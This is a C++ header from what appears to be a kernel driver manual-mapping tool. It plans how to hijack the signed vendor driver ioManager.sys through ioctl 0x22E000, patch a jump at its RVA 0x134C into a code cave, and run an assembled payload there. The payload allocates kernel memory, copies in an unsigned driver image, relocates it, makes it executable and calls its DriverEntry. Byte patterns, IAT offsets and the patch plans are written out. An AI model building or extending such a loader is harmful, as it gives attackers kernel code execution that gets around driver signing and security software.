#ifndef __DL_EXEC_PRIME_H__
#define __DL_EXEC_PRIME_H__

#include "Definitions.h"
#include "IoMngrBackend.h"
#include "StagingData.h"
#include "StagingPages.h"

// EXEC-PRIME (MapperEngine stage [5] exec half): the offline half of the
// entry invocation — everything that can be planned, assembled and diffed
// on the HOST, pinned by the offline suite. The kernel names it too: the
// invocation path is the 0x134C driver-own stub patch family per
// DL_EXEC_LEG_SYSCALL (0 = driver-own trampoline; 1 = live-syscall patch
// variant, never the built path), and every plan this module emits is
// probe-gated data for the runner (never fires).
//
// =======================================================
// INVOCATION DESIGN RUNG (opscan-i2/opscan3 verdicts + this session):
//
// Trigger: ioctl 0x22E000 is the dispatch surface nobody uses
//   (SendSingle/SendBatch pair 0x22E018/0x22E01C = cases 0x12DB/0x1355're
//   single/batch shapes — wait: 0x22E018 -> single op @0x132A,
//   0x22E01C -> batch @0x12DB; case 0 for 0x22E000 = the stub @0x134C:
//   `mov ebx,[rsp+0x30]; jmp 0x1563` — the status sink. The patches below
//   take over case 0 (0x134C) exclusively; no other fire path is touched.
//
// Trampoline patch (window @ioManager RVA 0x134C, the module's OWN code):
//   original bytes = 8B 5C 24 30 E9 0E 02 00 00 (9 bytes; pinned
//   constant; the installed file is pattern-gated before any patch).
//   patched window  = E9 rel32 (5 bytes: window[0..4] only) jumping to the
//   CAVE; the remaining 4 operand bytes of the old jmp are never executed
//   and stay untouched. rel32 = caveVa - (stubVa + 5).
//
// CAVE / HOST (the payload's home in ioManager.sys .text): the LEDGER
//   finds two kinds of audited space:
//     * gap caves - .text intervals NOT covered by any RUNTIME_FUNCTION
//       extent (MSVC int3 padding). The REAL ioManager.sys has ZERO of
//       them: 27 functions tile .text [0x1000..0x36E1] completely (banked
//       this session via the offline ledger probe).
//     * handler-body HOSTS - full function extents, usable when the engine
//       NEVER fires the lanes reaching them (the pinned policy table
//       kEngineUnusedHosts). A host is CLEAN when no FOREIGN branch lands
//       strictly inside it (its own internal flow expected; entry xrefs
//       expected) and no relocated value points into it.
//   On the real module the one clean policy host big enough is
//   0x1C78..0x1DF7 (383 bytes, the mode5 device-sequence lane); the
//   word-op family hosts (0x28A8 697B / 0x2B68 703B) are UNCLEAN (foreign
//   mid-branches). The payload emitter carries a hard SIZE CONTRACT:
//   <= 383 bytes (pinned by the offline suite).
//
// CAVE PAYLOAD (assembled by ExecPrime, byte-pinned; every runtime-unknown
//   value is a PATCHED IMMEDIATE — no rip-relative addressing anywhere):
//     invariants at arrival: rsp = the ioctl dispatch frame (16-aligned);
//     rsi = IRP (the 0x1563 tail writes [rsi+0x30] = status echo);
//     nonvolatiles preserved; ebx = the status the tail will echo.
//     body (see ExecPrime.cpp for the byte-pinned emitter):
//       6 nonvolatile pushes (16-align preserved), sub rsp (shadow+spills)
//       scratchVa = MmMapIoSpace(scratchPa(4KB), MmCached)   [patched PA]
//       FAIL (single loud tag 0xC0000170) if scratch unmapped
//       mode = byte [scratchVa+0x00]  — runner sets 0 before fire1,
//                                          1 before fire2 (AWE view)
//       mode 0: A = MmAllocateContiguousMemorySpecifyCache(
//                   pageCount*0x1000, 0, 0xFFFFFFFF, 0, MmCached)
//       mode 1: A = qword [scratchVa + 0x08] (fire1's report; null => FAIL)
//       mirror loop over the PFN table IN THE SCRATCH PAGE (+0x10, u32 PA
//       per staged page, written by the runner through its own view):
//           pageVa = MmMapIoSpace(PA, 0x1000, MmCached)  (null => FAIL)
//           memcpy(pageVa, A + i*0x1000, 0x1000) via the driver's OWN CRT
//           memcpy @0x31E0 (E8 rel32), then MmUnmapIoSpace(pageVa, 0x1000)
//       mode 0: qword [scratchVa+0x08] = A; ebx = 0 (success echo)
//       mode 1: rax = A + entryRva; rcx = A + drObjRva;
//               rdx = A + regPathUStrRva; call rax (DriverEntry ABI);
//               ebx = eax (entry NTSTATUS = the fire's IoStatus echo);
//               freeAfterEntry (patched imm8 at rsp+0x40): when true →
//               MmFreeContiguousMemory(A) — the call-then-free contract
//               (.dbg/KDMAPPER-POSTFREE-BSOD.md warns against it for
//               hooking drivers; the residency plan flag drives it).
//       restore regs; jmp 0x1563 (rel32; the original case's tail)
//   SCRATCH PAGE LAYOUT (the runner's AWE view): byte0 = mode,
//   byte1 = spare, qword@0x08 = A report, +0x10.. = the u32 PA table.
//   The payload's function pointers (MmMapIoSpace / MmUnmapIoSpace /
//   MmAllocateContiguousMemorySpecifyCache / MmFreeContiguousMemory) are
//   the IAT slot VALUES the runner reads live via op6 mode5 (kernel-VA
//   read — the E-MATRIX banked verdict) and patches as imm64 movabs
//   immediates. rva constants are emit-time patched too (entry/drObj/
//   regPath RVAs, sizes, PFN entries, FREEFLAG, the fail tag).
//
// THE TWO FIRES (runner-side, raw DeviceIoControl 0x22E000, 8-byte buffer):
//   fire1 (mode 0): payload allocates A (contiguous kernel space), MIRRORS
//     every staged AWE page into A (memcpy), reports A into the scratch
//     page (qword @0x08) — the host reads A straight from its own view of
//     the SAME scratch page's PFN (coherent WB mapping).
//   host (between fires): ExecPrime::PlanStage2(pageContentStartUpdated)
//     applies the relocation delta at A: fresh file-layout copy →
//     Relocator::Apply(newBase = A) → StagingData::MapLoadedLayout →
//     runtime-fill stamps (DriverStart = A; name/reg buffers = A + RVA;
//     DriverInit = A + entryRva) → DIFF vs the committed staging bytes →
//     op3 Write rows + op3 Read verify rows (surgical, diff-only).
//   fire2 (mode 1): payload re-mirrors EVERYTHING (picking up the delta
//     patches and the runtime fills), then calls DriverEntry(A + entryRva)
//     with a real DRIVER_OBJECT and RegistryPath.
//
// RUNTIME VA CONTRACT: A decides the relocation delta and every fill value.
//   A is a CONTIGUOUS kernel allocation made BY THE PAYLOAD at fire1 —
//   exactly why relocation delta changes belong to the runner's priming
//   (opscan-i2: the backend cannot convert a foreign VA to a PA, and the
//   sparse AWE staging pages cannot be covered by ONE MmMapIoSpace call).
//   The mirror-into-contig design is the honest bridge: staged content
//   (delta-0, zero fills) arrives via op3 into OUR <4GB AWE pages; the
//   payload re-materializes it at A for the entry call.
//
// RESIDENCY CONTRACT: fire2 honors plan.keepImageResident: keep-free-mimic
//   (default) = the payload frees A after DriverEntry returns — exactly
//   kdmapper's call-then-free contract, and the .dbg note's BSOD warning
//   for deep-hooking subjects applies unmodified. KeepResident = the
//   payload leaves A allocated (leak — the documented contract of the
//   same name under stage [6]).
//
// HYGIENE: every kernel-memory edit this module plans is a byte write into
//   (a) the backend driver's OWN code (window + cave), or (b) engine-owned
//   staging pages. Never file-mapped EDR/Defender/AC/BSOD-adjacent kernels
//   — anything outside ioManager.sys is out of scope BY CONSTRUCTION. The
//   pattern gate (window/cave byte identity vs the FILE bytes) aborts
//   loudly on any mismatch — a different ioManager.sys build/provider on
//   the host cannot be silently patched.
//
// probe-gating is the RUNNER's contract like every other fire; nothing
// here opens a device or sends an IRP.

#include <array>
#include <cstdint>
#include <string>
#include <vector>

namespace dl
{
    // ---- window constants (pinned per opscan3 byte stream) ----------------
    inline constexpr uint32_t kWindowStubRva = 0x134C;
    inline constexpr uint32_t kWindowTailRva = 0x1563;  // the fail/status sink
    inline constexpr uint32_t kWindowCopyRva = 0x31E0;  // in-module CRT memcpy
    inline constexpr size_t   kWindowBytes   = 9;
    // `mov ebx,[rsp+0x30]; jmp 0x1563` — verbatim opscan3 @0x134C:
    inline const std::array<uint8_t, kWindowBytes> kWindowOriginal =
        {0x8B, 0x5C, 0x24, 0x30, 0xE9, 0x0E, 0x02, 0x00, 0x00};

    // IAT slot RVAs (opscan3 printed surface; op6-read targets for the
    // patched imm64 function pointers).
    inline constexpr uint32_t kIatMapRva     = 0x4050;  // MmMapIoSpace
    inline constexpr uint32_t kIatUnmapRva   = 0x4040;  // MmUnmapIoSpace
    inline constexpr uint32_t kIatSpecifyRva = 0x40D8;  // MmAllocateContiguous
    inline constexpr uint32_t kIatFreeRva    = 0x40C0;  // MmFreeContiguousMemory
    inline constexpr uint32_t kIatGetPhysRva = 0x40C8;  // MmGetPhysicalAddress

    // ENGINE-UNUSED HOST POLICY (pinned per the opscan-i2/opscan3 rungs):
    // function-entry RVAs whose lanes this engine NEVER fires. A host from
    // the ledger is usable as the payload host only when its entry is in
    // this table (the runner passes it to PlanStage1; the lib stays
    // policy-free and testable).
    //   0x19E8 op5 CMOS executor (op5 = ps2/cmos family: forbidden)
    //   0x262C/0x2704 word-op 0x202/0x203 tag-swap snippets (EC family)
    //   0x27D4/0x28A8 SMBIOS-anchored patch submit + 0x88-frame server
    //   0x2B68  word-op 0x206 handler
    //   0x2FE0/0x3042/0x2F20/0x2C34/0x2D00 firmware mailbox family
    //          (decode-only / engine-FORBIDDEN to FIRE; hosting a payload
    //          in their bodies never invokes the mailbox)
    //   0x1C78  mode5 device-sequence lane (NOT a copy primitive per the
    //          rung; engine never dispatches it)
    inline constexpr uint32_t kEngineUnusedHosts[] = {
        0x19E8u, 0x262Cu, 0x2704u, 0x27D4u, 0x28A8u, 0x2B68u,
        0x2FE0u, 0x3042u, 0x2F20u, 0x2C34u, 0x2D00u, 0x1C78u,
    };

    // ---- cave ledger -------------------------------------------------------
    struct CaveLedger
    {
        struct Cave
        {
            uint32_t rva       = 0;   // byte start inside .text
            uint32_t byteCount = 0;   // run length
            bool     int3Run   = false; // all bytes 0xCC (MSVC padding)
        };

        // HANDLER-BODY HOST: a .text function extent usable as the payload
        // host when the engine never fires the lanes reaching it (the
        // pinned policy table). clean = no branch lands INSIDE the extent
        // (entry xrefs expected) and no relocated value points into it.
        // foreign[] records up to kMaxForeignXrefs branch SOURCES landing
        // strictly inside (a host is TRANSITIVELY DEAD - and usable - when
        // every foreign source itself sits inside a policy host; the rung's
        // word-op family shares tails exactly that way).
        struct Host
        {
            static constexpr size_t kMaxForeignXrefs = 8;
            uint32_t begin = 0;
            uint32_t end   = 0;
            bool     clean = false;
            bool     relocDirty = false;  // a relocated value points inside
                                          // (restore bytes would rotate)
            uint32_t foreign[kMaxForeignXrefs] = {};
            uint32_t foreignCount = 0;
            bool     foreignOverflow = false; // more than the cap: refuse
                                              // (an unchecked source class)
        };

        uint32_t textRva = 0, textSize = 0;
        uint32_t pdataRva = 0, pdataSize = 0;
        uint32_t functionCount  = 0;   // RUNTIME_FUNCTION extents in .text
        uint32_t relocationVeto = 0;   // reloc directives landing in .text
                                       // (informational; not view gating)
        std::vector<Cave> caves;       // gap candidates (audit-free)
        std::vector<Host> hosts;       // every .text function extent

        const Cave* Pick(size_t minBytes) const
        {
            const Cave* best = nullptr;
            for (const Cave& c : caves)
                if (c.byteCount >= minBytes && (!best || c.byteCount > best->byteCount))
                    best = &c;
            return best;
        }

        // Largest clean host containing rva (policy-filtered by the caller).
        const Host* HostAt(uint32_t rva) const
        {
            const Host* best = nullptr;
            for (const Host& h : hosts)
                if (h.clean && rva >= h.begin && rva < h.end &&
                    (!best || (h.end - h.begin) > (best->end - best->begin)))
                    best = &h;
            return best;
        }
    };

    // ---- exec-prime plans --------------------------------------------------
    struct Stage1Plan
    {
        std::vector<uint8_t> windowPatch;   // 5 bytes: E9 rel32 -> cave
        std::vector<uint8_t> payloadBytes;  // cave: code + pad + PFN table
        uint32_t             caveRva   = 0;
        uint32_t             codeBytes = 0;    // payload code stride (table base)

        // op3 Write rows over (stub page PFN) + (cave page PFN):
        std::vector<StagingOp> patchOps;

        // op3 Write rows restoring the file-image bytes (window + cave).
        std::vector<StagingOp> restoreOps;

        // diagnostics
        uint64_t stubVa = 0;
        uint64_t caveVa = 0;
        int64_t  windowRel32 = 0;    // caveVa - (stubVa + 5)
    };

    struct Stage2Plan
    {
        // Diff rows over the staged pages: byte-diff between the committed
        // content (delta-0, zero fills) and the page copy re-materialized
        // at A (delta applied + runtime-fill stamps). PA-free since the
        // u64 wire widening: both consumers apply the rows through the
        // user views (layoutRva carries everything).
        std::vector<StagingOp> writeOps;
        std::vector<StagingOp> readOps;

        uint64_t contigBase = 0;
        int64_t  delta      = 0;
    };

    // ---- payload parameters ------------------------------------------------
    struct PayloadParams
    {
        uint64_t stubVa = 0;     // module load VA of the 0x134C window
        uint32_t caveRva = 0;    // chosen cave start (from the ledger, live)
        uint64_t scratchPa = 0;  // fire scratch page's PA (any PA; the
                                 // payload opens it via 64-bit MmMapIoSpace)
        uint32_t pageCount = 0;  // staged pages mirrored into A
        uint32_t lenBytes  = 0;  // pageCount * 0x1000 (contig alloc size)
        uint32_t entryRva  = 0;
        uint32_t drObjRva  = 0;
        uint32_t regPathUStrRva = 0;
        bool     freeAfterEntry = false;   // plan.keepImageResident inverse

        uint64_t mapFn    = 0;   // MmMapIoSpace value (op6-read, live)
        uint64_t unmapFn  = 0;
        uint64_t specifyFn = 0;
        uint64_t freeFn   = 0;
        uint64_t getPhysFn = 0;  // MmGetPhysicalAddress value (IAT +0x40C8):
                                 // the contig alloc's NX pages get an
                                 // EXECUTABLE MmMapIoSpace alias over the
                                 // same physical range (fire #5: the entry
                                 // fetch at A+0x1730 faulted NX on the
                                 // allocation's data mapping)

        const uint64_t* stagedPa = nullptr;  // PA per staged page (PFN<<12;
                                             // any PA - u64 wire)
        size_t          stagedCount = 0;
    };

    class ExecPrime
    {
    public:
        // Cave ledger from FILE-layout image bytes. Structural refusals are
        // loud (no .text, bad .pdata shape, overlapping extents). Every
        // candidate passes the xref + relocation audits.
        static bool LoadLedger(const std::vector<uint8_t>& fileBytes,
                               CaveLedger& out, std::string& diag);

        // The stage-1 plan: window patch bytes + payload assembly + op3
        // patch/restore rows. stubPa/cavePa are PFNs of the pages holding
        // the window and the cave (PA = PFN<<12). allowHighPfn: when the
        // caller routes rows above the u32 op3 wire through another
        // channel (the TS u64 write leg), the <4GB ceiling is not
        // enforced. The payload host RVA
        // must sit inside a ledger gap cave OR inside a CLEAN handler-body
        // host whose entry is in the caller's policy list
        // (allowedHosts/allowedHostCount; the runner passes
        // kEngineUnusedHosts - the lib itself is policy-free).
        static bool PlanStage1(const std::vector<uint8_t>& fileBytes,
                               const CaveLedger& ledger,
                               uint64_t stubVa, uint32_t stubPagePfn,
                               uint32_t cavePagePfn,
                               const uint32_t* allowedHosts,
                               size_t allowedHostCount,
                               const PayloadParams& payload,
                               Stage1Plan& out, std::string& diag,
                               bool allowHighPfn = false);

        // The stage-2 plan: relocation delta at A + runtime fills, DIFFED
        // against the committed content. fileBytes = ORIGINAL file-layout
        // image (fresh copy semantics: Apply mutates a local clone).
        static bool PlanStage2(const std::vector<uint8_t>& fileBytes,
                               uint64_t contigBase,
                               const StagingContent& committed,
                               const std::vector<StagingPage>& pages,
                               Stage2Plan& out, std::string& diag);
    };

} // namespace dl

#endif // __DL_EXEC_PRIME_H__
